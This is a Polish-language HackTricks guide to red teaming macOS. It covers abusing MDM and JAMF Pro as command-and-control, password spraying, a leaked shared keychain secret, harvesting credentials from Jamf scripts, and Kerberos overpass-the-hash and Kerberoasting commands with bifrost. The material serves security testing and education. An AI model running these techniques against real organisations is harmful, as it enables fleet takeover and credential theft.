# <span class="translation-source-anchor" id="macos-red-teaming"></span>Testy red teamowe w macOS

{{#include ../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="abusing-mdms"></span>Nadużywanie systemów MDM

- JAMF Pro: `jamf checkJSSConnection`
- Kandji

Jeśli uda Ci się **przejąć dane uwierzytelniające administratora** i uzyskać dostęp do platformy zarządzania, możesz **potencjalnie przejąć wszystkie komputery** , rozpowszechniając na nich swoje złośliwe oprogramowanie.

W testach red teamowych w środowiskach macOS zdecydowanie zaleca się zrozumienie działania systemów MDM:


{{#ref}}
macos-mdm/
{{#endref}}

### <span class="translation-source-anchor" id="using-mdm-as-a-c2"></span>Używanie MDM jako C2

MDM będzie mieć uprawnienia do instalowania, pobierania informacji o profilach lub ich usuwania, instalowania aplikacji, tworzenia lokalnych kont administratora, ustawiania hasła oprogramowania układowego, zmiany klucza FileVault...

Aby uruchomić własny MDM, musisz **uzyskać podpis dostawcy pod swoim CSR**, co możesz spróbować zrobić za pomocą [**https://mdmcert.download/**](https://mdmcert.download/). Aby uruchomić własny MDM dla urządzeń Apple, możesz użyć [**MicroMDM**](https://github.com/micromdm/micromdm).

Rejestracja MDM **nie** powoduje automatycznie, że certyfikat TLS serwera zarządzającego staje się zaufanym urzędem certyfikacji ani nie przyznaje tożsamości do podpisywania aplikacji. Jeśli serwer korzysta z prywatnego urzędu certyfikacji, jego certyfikaty główne i pośrednie należy dostarczyć w profilu rejestracji lub osobnym profilu zaufania. Tożsamość klienta używana do uwierzytelniania MDM jest odrębnym certyfikatem.<sup>[[7]](#references)</sup>

Pobrany profil rejestracji MDM (`.mobileconfig`) należy otworzyć i zatwierdzić w **Ustawieniach systemowych → Ogólne → Zarządzanie urządzeniem**. Samo umieszczenie go w pliku `.pkg` zainstalowanym z uprawnieniami roota lub w pliku ZIP otwartym w Safari nie spowoduje cichej rejestracji aktualnego komputera Mac. Zobacz [działanie profili konfiguracji](../macos-auto-start-locations.md#configuration-profiles-mobileconfig).<sup>[[8]](#references)</sup>

Automatyczna rejestracja urządzenia podczas Asystenta konfiguracji to odrębny proces. Informacje o jego innych wymaganiach wstępnych znajdziesz w sekcji [nieautoryzowana rejestracja urządzenia należącego do innej organizacji](macos-mdm/enrolling-devices-in-other-organisations.md).<sup>[[9]](#references)</sup>

Technika ta jest wykorzystywana przez **agenta Mythic Orthrus** .

### <span class="translation-source-anchor" id="deploying-a-package-through-a-controlled-mdm"></span>Wdrażanie pakietu za pośrednictwem kontrolowanego MDM

Na **nadzorowanym komputerze Mac z systemem macOS 26 lub nowszym** kontrola nad usługą MDM umożliwia deklarację `com.apple.configuration.package` w zakresie systemowym.<sup>[[10]](#references)</sup> Pakiet musi być podpisany w sposób weryfikowalny przez urządzenie, ale jego aplikacja nie wymaga osobnego podpisu Developer ID: Gatekeeper nie sprawdza aplikacji instalowanych za pośrednictwem zarządzania urządzeniami.<sup>[[11]](#references)</sup> Sam zaufany certyfikat TLS serwera nie zapewnia operatorowi klucza prywatnego ani uprawnienia do podpisywania wymaganego do podpisania pakietu.<sup>[[11]](#references)[[12]](#references)</sup>

Zbuduj podpisany pakiet testowy, oblicz jego skrót i opublikuj pakiet oraz plik plist `ManifestURL` przez HTTPS. Manifest musi zawierać jeden zasób `software-package` wraz z jego adresem URL i sumą SHA-256, a także unikatowe wartości `bundle-identifier` i `bundle-version`.<sup>[[11]](#references)</sup> Następnie wyślij deklarację pakietu z adresem URL manifestu i ustaw `InstallBehavior.Install` na `Required`; sprawdź element stanu `package.list`, aby zweryfikować instalację lub wykryć błędy.<sup>[[10]](#references)[[11]](#references)</sup>

```bash
pkgbuild --component ./Test.app --install-location /Applications --sign "Package Signing Certificate" ./Test.pkg
shasum -a 256 ./Test.pkg
```

Minimalna deklaracja wymaganej instalacji, przesłana za pośrednictwem usługi MDM, wygląda tak (zamień adres URL i oba UUID-y).<sup>[[10]](#references)</sup>

```json
{
  "Type": "com.apple.configuration.package",
  "Identifier": "11111111-1111-4111-8111-111111111111",
  "ServerToken": "22222222-2222-4222-8222-222222222222",
  "Payload": {
    "ManifestURL": "https://mdm.example.org/TestPackage.plist",
    "InstallBehavior": {"Install": "Required"}
  }
}
```

### <span class="translation-source-anchor" id="abusing-jamf-pro"></span>Wykorzystywanie JAMF PRO

JAMF może uruchamiać **niestandardowe skrypty** (skrypty opracowane przez administratora systemu), **natywne ładunki** (tworzenie kont lokalnych, ustawianie hasła EFI, monitorowanie plików/procesów...) oraz **MDM** (konfiguracje urządzeń, certyfikaty urządzeń...).<sup>[[5]](#references)</sup>

#### <span class="translation-source-anchor" id="jamf-self-enrolment"></span>Samodzielna rejestracja w JAMF

Odwiedź stronę taką jak `https://<company-name>.jamfcloud.com/enroll/`, aby sprawdzić, czy mają **włączoną samodzielną rejestrację**. Jeśli tak, może ona **poprosić o dane logowania**.

Możesz użyć skryptu [**JamfSniper.py**](https://github.com/WithSecureLabs/Jamf-Attack-Toolkit/blob/master/JamfSniper.py), aby przeprowadzić atak polegający na rozpylaniu haseł.

Ponadto po znalezieniu prawidłowych danych logowania możesz spróbować siłowo odgadnąć nazwy innych użytkowników za pomocą poniższego formularza:

![Wykorzystywanie JAMF PRO — samodzielna rejestracja w JAMF: Ponadto po znalezieniu prawidłowych danych logowania możesz spróbować siłowo odgadnąć nazwy innych użytkowników za pomocą poniższego formularza](<../../images/image (107).png>)

#### <span class="translation-source-anchor" id="jamf-device-authentication"></span>Uwierzytelnianie urządzeń JAMF

<figure><img src="../../images/image (167).png" alt=""><figcaption></figcaption></figure>

Plik binarny **`jamf`** zawierał sekret służący do otwarcia pęku kluczy, który w chwili odkrycia był **wspólny** dla wszystkich. Sekret ten brzmiał: **`jk23ucnq91jfu9aj`**.<sup>[[5]](#references)</sup>\
Ponadto jamf **utrzymuje się** jako **LaunchDaemon** w pliku **`/Library/LaunchAgents/com.jamf.management.agent.plist`**

#### <span class="translation-source-anchor" id="jamf-device-takeover"></span>Przejęcie urządzenia JAMF

**Adres URL** **JSS** (Jamf Software Server), którego będzie używać **`jamf`** , znajduje się w **`/Library/Preferences/com.jamfsoftware.jamf.plist`**.\
Ten plik zawiera adres URL:

```bash
plutil -convert xml1 -o - /Library/Preferences/com.jamfsoftware.jamf.plist

[...]
	<key>is_virtual_machine</key>
	<false/>
	<key>jss_url</key>
	<string>https://subdomain-company.jamfcloud.com/</string>
	<key>last_management_framework_change_id</key>
	<integer>4</integer>
[...]
```

Atakujący może więc umieścić złośliwy pakiet (`pkg`), który podczas instalacji **nadpisze ten plik** , ustawiając **adres URL na nasłuchujący serwer C2 Mythic agenta Typhon** , co pozwoli wykorzystać JAMF jako C2.

```bash
# After changing the URL you could wait for it to be reloaded or execute:
sudo jamf policy -id 0

# TODO: There is an ID, maybe it's possible to have the real jamf connection and another one to the C2
```

#### <span class="translation-source-anchor" id="jamf-impersonation"></span>Podszywanie się pod JAMF

Aby **podszyć się pod komunikację** między urządzeniem a JMF, potrzebujesz:

- **UUID** urządzenia: `ioreg -d2 -c IOPlatformExpertDevice | awk -F" '/IOPlatformUUID/{print $(NF-1)}'`
- **Pęku kluczy JAMF** z lokalizacji: `/Library/Application\ Support/Jamf/JAMF.keychain`, który zawiera certyfikat urządzenia

Mając te informacje, **utwórz maszynę wirtualną** ze **skradzionym** sprzętowym **UUID** i z **wyłączonym SIP**, umieść **pęk kluczy JAMF,** **podepnij się** do **agenta** Jamf i wykradnij jego informacje.

#### <span class="translation-source-anchor" id="secrets-stealing"></span>Kradzież sekretów

<figure><img src="../../images/image (1025).png" alt=""><figcaption><p>a</p></figcaption></figure>

Możesz także monitorować lokalizację `/Library/Application Support/Jamf/tmp/` w poszukiwaniu **niestandardowych skryptów** , które administratorzy mogą chcieć uruchomić za pośrednictwem Jamf, ponieważ są tam **umieszczane, uruchamiane i usuwane**. Skrypty te **mogą zawierać dane logowania**.

Jednak **dane uwierzytelniające** mogą być przekazywane tym skryptom jako **parametry**, dlatego należy monitorować `ps aux | grep -i jamf` (nawet bez uprawnień administratora).

Skrypt [**JamfExplorer.py**](https://github.com/WithSecureLabs/Jamf-Attack-Toolkit/blob/master/JamfExplorer.py) może nasłuchiwać na dodawanie nowych plików i nowe argumenty procesów.

### <span class="translation-source-anchor" id="macos-remote-access"></span>Zdalny dostęp do macOS

A także o „specjalnych” **protokołach** **sieciowych** systemu **macOS** :


{{#ref}}
../macos-security-and-privilege-escalation/macos-protocols.md
{{#endref}}

## Active Directory

Czasami okaże się, że **komputer z systemem macOS jest podłączony do AD**. W takiej sytuacji spróbuj **wyliczyć** zasoby Active Directory tak, jak zwykle. Przydatne **informacje** znajdziesz na następujących stronach:


{{#ref}}
../../network-services-pentesting/pentesting-ldap.md
{{#endref}}


{{#ref}}
../../windows-hardening/active-directory-methodology/
{{#endref}}


{{#ref}}
../../network-services-pentesting/pentesting-kerberos-88/
{{#endref}}

Pomocne może być również **lokalne narzędzie systemu macOS** `dscl`:

```bash
dscl "/Active Directory/[Domain]/All Domains" ls /
```

Istnieją również narzędzia przygotowane dla systemu macOS, które automatycznie wyliczają zasoby AD i umożliwiają pracę z Kerberosem:

- [**Machound**](https://github.com/XMCyber/MacHound): MacHound to rozszerzenie narzędzia do audytu Bloodhound, które umożliwia zbieranie i wczytywanie relacji Active Directory na hostach z systemem macOS.<sup>[[2]](#references)</sup>
- [**Bifrost**](https://github.com/its-a-feature/bifrost): Bifrost to projekt Objective-C zaprojektowany do interakcji z interfejsami API Heimdal krb5 w systemie macOS. Celem projektu jest umożliwienie dokładniejszego testowania zabezpieczeń Kerberosa na urządzeniach z systemem macOS przy użyciu natywnych interfejsów API, bez konieczności instalowania na urządzeniu docelowym jakichkolwiek innych platform ani pakietów.
- [**Orchard**](https://github.com/its-a-feature/Orchard): narzędzie JavaScript for Automation (JXA) do wyliczania zasobów Active Directory.

### <span class="translation-source-anchor" id="domain-information"></span>Informacje o domenie

```bash
echo show com.apple.opendirectoryd.ActiveDirectory | scutil
```

### <span class="translation-source-anchor" id="users"></span>Użytkownicy

Trzy typy użytkowników systemu macOS to:

- **Użytkownicy lokalni** — zarządzani przez lokalną usługę OpenDirectory, nie są w żaden sposób połączeni z Active Directory.
- **Użytkownicy sieciowi** — ulotni użytkownicy Active Directory, którzy do uwierzytelnienia wymagają połączenia z serwerem DC.
- **Użytkownicy mobilni** — użytkownicy Active Directory, których dane uwierzytelniające i pliki są lokalnie przechowywane w kopii zapasowej.

Lokalne informacje o użytkownikach i grupach są przechowywane w folderze _/var/db/dslocal/nodes/Default._\
Na przykład informacje o użytkowniku o nazwie _mark_ są przechowywane w pliku _/var/db/dslocal/nodes/Default/users/mark.plist_ , a informacje o grupie _admin_ znajdują się w pliku _/var/db/dslocal/nodes/Default/groups/admin.plist_.

Oprócz krawędzi HasSession i AdminTo **MacHound dodaje do bazy danych Bloodhound trzy nowe krawędzie** :<sup>[[2]](#references)</sup>

- **CanSSH** — podmiot może łączyć się z hostem przez SSH
- **CanVNC** — podmiot może łączyć się z hostem przez VNC
- **CanAE** — podmiot może wykonywać skrypty AppleEvent na hoście

```bash
#User enumeration
dscl . ls /Users
dscl . read /Users/[username]
dscl "/Active Directory/TEST/All Domains" ls /Users
dscl "/Active Directory/TEST/All Domains" read /Users/[username]
dscacheutil -q user

#Computer enumeration
dscl "/Active Directory/TEST/All Domains" ls /Computers
dscl "/Active Directory/TEST/All Domains" read "/Computers/[compname]$"

#Group enumeration
dscl . ls /Groups
dscl . read "/Groups/[groupname]"
dscl "/Active Directory/TEST/All Domains" ls /Groups
dscl "/Active Directory/TEST/All Domains" read "/Groups/[groupname]"

#Domain Information
dsconfigad -show
```

Więcej informacji w [https://its-a-feature.github.io/posts/2018/01/Active-Directory-Discovery-with-a-Mac/](https://its-a-feature.github.io/posts/2018/01/Active-Directory-Discovery-with-a-Mac/)<sup>[[3]](#references)[[6]](#references)</sup>

### <span class="translation-source-anchor" id="computer-password"></span>Hasło Computer$

Uzyskaj hasła za pomocą:

```bash
bifrost --action askhash --username [name] --password [password] --domain [domain]
```

Hasło **`Computer$`** można znaleźć w pęku kluczy systemowych.

### <span class="translation-source-anchor" id="over-pass-the-hash"></span>Atak polegający na wykorzystaniu skrótu do uzyskania biletu Kerberos

Uzyskaj TGT dla określonego użytkownika i usługi:

```bash
bifrost --action asktgt --username [user] --domain [domain.com] \
       --hash [hash] --enctype [enctype] --keytab [/path/to/keytab]
```

Po uzyskaniu TGT można wstrzyknąć go do bieżącej sesji za pomocą:

```bash
bifrost --action asktgt --username test_lab_admin \
       --hash CF59D3256B62EE655F6430B0F80701EE05A0885B8B52E9C2480154AFA62E78 \
       --enctype aes256 --domain test.lab.local
```

### Kerberoasting

```bash
bifrost --action asktgs --spn [service] --domain [domain.com] \
       --username [user] --hash [hash] --enctype [enctype]
```

Uzyskane bilety usługi można wykorzystać do próby uzyskania dostępu do udziałów na innych komputerach:

```bash
smbutil view //computer.fqdn
mount -t smbfs //server/folder /local/mount/point
```

## <span class="translation-source-anchor" id="accessing-the-keychain"></span>Uzyskiwanie dostępu do pęku kluczy

Pęk kluczy najprawdopodobniej zawiera poufne informacje, których dostęp bez wywoływania monitu może pomóc w dalszym prowadzeniu ćwiczenia red team:


{{#ref}}
macos-keychain.md
{{#endref}}

## <span class="translation-source-anchor" id="external-services"></span>Usługi zewnętrzne

Testy red team w systemie macOS różnią się od testów red team w systemie Windows, ponieważ zazwyczaj **macOS jest bezpośrednio zintegrowany z kilkoma platformami zewnętrznymi**. Częstą konfiguracją macOS jest logowanie się do komputera przy użyciu **zsynchronizowanych poświadczeń OneLogin oraz uzyskiwanie dostępu do kilku usług zewnętrznych** (takich jak GitHub, AWS itp.) za pośrednictwem OneLogin.

## <span class="translation-source-anchor" id="misc-red-team-techniques"></span>Różne techniki red team

### Safari

Gdy plik zostanie pobrany w Safari i jest „bezpieczny”, zostanie **automatycznie otwarty**. Na przykład **pobrane archiwum ZIP** zostanie automatycznie rozpakowane:<sup>[[1]](#references)</sup>

<figure><img src="../../images/image (226).png" alt=""><figcaption></figcaption></figure>



## <span class="translation-source-anchor" id="references"></span>Źródła

- [1] [Gone Apple Pickin': testy red team w środowiskach macOS w 2021 roku — Cedric Owens (DEF CON 29)](https://www.youtube.com/watch?v=IiMladUbL6E)
- [2] [Przedstawiamy MacHound: rozwiązanie do przeprowadzania ataków na usługę Active Directory w systemie macOS](https://medium.com/xm-cyber/introducing-machound-a-solution-to-macos-active-directory-based-attacks-2a425f0a22b6)
- [3] [its-a-feature — polecenia wyliczania domeny (odpowiedniki dscl / net / ldapsearch)](https://gist.github.com/its-a-feature/1a34f597fb30985a2742bb16116e74e0)
- [4] [Przejdź na ciemną stronę, mamy jabłka: jak zmienić zarządzanie macOS w narzędzie do ataków](https://www.youtube.com/watch?v=pOQOh07eMxY)
- [5] [OBTS v3.0: „Perspektywa atakującego na konfiguracje Jamf” — Luke Roberts / Calum Hall](https://www.youtube.com/watch?v=ju1IYWUv4ZA)
- [6] [Wykrywanie usługi Active Directory za pomocą komputera Mac — its-a-feature](https://its-a-feature.github.io/posts/2018/01/Active-Directory-Discovery-with-a-Mac/)
- [7] [Apple — zarządzanie certyfikatami usług zarządzania urządzeniami i urządzeń](https://developer.apple.com/documentation/devicemanagement/managing-certificates-for-device-management-services-and-devices)
- [8] [Apple — Korzystanie z profili konfiguracyjnych na Macu](https://support.apple.com/en-gb/guide/mac-help/mh35561/mac)
- [9] [Apple — Wdrażanie profili rejestracji zarządzania urządzeniami](https://developer.apple.com/documentation/devicemanagement/deploying-device-management-enrollment-profiles)
- [10] [Apple — Deklaracja pakietu](https://developer.apple.com/documentation/devicemanagement/package)
- [11] [Apple — Instalowanie pakietów](https://developer.apple.com/documentation/devicemanagement/installing-packages)
- [12] [Apple — Tożsamości](https://developer.apple.com/documentation/security/identities)
{{#include ../../banners/hacktricks-training.md}}
